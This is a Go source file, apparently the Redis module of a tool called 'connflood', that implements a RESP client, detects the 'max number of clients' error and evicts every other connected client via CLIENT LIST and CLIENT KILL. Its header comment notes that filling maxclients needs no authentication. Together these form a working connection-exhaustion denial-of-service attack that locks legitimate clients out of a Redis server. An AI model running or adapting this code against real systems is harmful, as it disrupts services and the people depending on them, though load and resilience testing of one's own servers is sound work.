// The redis client of connflood: RESP, with AUTH when a password is given;
// eviction with CLIENT KILL on other clients (Redis counts every TCP client
// toward maxclients regardless of auth, so flooding needs no login).
package main

import (
	"bufio"
	"fmt"
	"net"
	"strconv"
	"strings"
	"time"
)

type redisProto struct{}

func (redisProto) full(err error) bool {
	return err != nil && strings.Contains(strings.ToLower(err.Error()), "max number of clients")
}

func respCommand(args ...string) []byte {
	var b strings.Builder
	fmt.Fprintf(&b, "*%d\r\n", len(args))
	for _, a := range args {
		fmt.Fprintf(&b, "$%d\r\n%s\r\n", len(a), a)
	}
	return []byte(b.String())
}

// respReply reads one reply and returns it as a string (bulk/simple string,
// or the decimal form of an integer); an error reply is returned as an error.
func respReply(r *bufio.Reader) (string, error) {
	line, err := r.ReadString('\n')
	if err != nil {
		return "", err
	}
	line = strings.TrimRight(line, "\r\n")
	if len(line) == 0 {
		return "", fmt.Errorf("redis: empty reply line")
	}
	switch line[0] {
	case '+', ':':
		return line[1:], nil
	case '-':
		return "", fmt.Errorf("redis: %s", line[1:])
	case '$':
		n, err := strconv.Atoi(line[1:])
		if err != nil || n < 0 {
			return "", nil // nil bulk string
		}
		buf := make([]byte, n+2)
		if _, err := ioReadFull(r, buf); err != nil {
			return "", err
		}
		return string(buf[:n]), nil
	case '*':
		n, _ := strconv.Atoi(line[1:])
		var parts []string
		for i := 0; i < n; i++ {
			p, err := respReply(r)
			if err != nil {
				return "", err
			}
			parts = append(parts, p)
		}
		return strings.Join(parts, "\n"), nil
	}
	return "", fmt.Errorf("redis: unexpected reply %q", line)
}

func ioReadFull(r *bufio.Reader, buf []byte) (int, error) {
	n := 0
	for n < len(buf) {
		k, err := r.Read(buf[n:])
		n += k
		if err != nil {
			return n, err
		}
	}
	return n, nil
}

func redisCmd(c net.Conn, r *bufio.Reader, args ...string) (string, error) {
	if _, err := c.Write(respCommand(args...)); err != nil {
		return "", err
	}
	return respReply(r)
}

func (redisProto) connect(addr, _, db, password string) (net.Conn, error) {
	c, err := net.DialTimeout("tcp", addr, 3*time.Second)
	if err != nil {
		return nil, err
	}
	c.SetDeadline(time.Now().Add(10 * time.Second))
	r := bufio.NewReader(c)
	if password != "" {
		if _, err := redisCmd(c, r, "AUTH", password); err != nil {
			c.Close()
			return nil, err
		}
	}
	if db != "" {
		if _, err := redisCmd(c, r, "SELECT", db); err != nil {
			c.Close()
			return nil, err
		}
	}
	if _, err := redisCmd(c, r, "CLIENT", "SETNAME", appName); err != nil {
		c.Close()
		return nil, err
	}
	c.SetDeadline(time.Time{})
	return c, nil
}

func (redisProto) evict(control net.Conn) error {
	control.SetDeadline(time.Now().Add(10 * time.Second))
	defer control.SetDeadline(time.Time{})
	r := bufio.NewReader(control)
	list, err := redisCmd(control, r, "CLIENT", "LIST")
	if err != nil {
		return err
	}
	for _, line := range strings.Split(list, "\n") {
		if line == "" || strings.Contains(line, "name="+appName) {
			continue
		}
		var id string
		for _, f := range strings.Fields(line) {
			if v, ok := strings.CutPrefix(f, "id="); ok {
				id = v
			}
		}
		if id != "" {
			if _, err := redisCmd(control, r, "CLIENT", "KILL", "ID", id); err != nil {
				return err
			}
		}
	}
	return nil
}
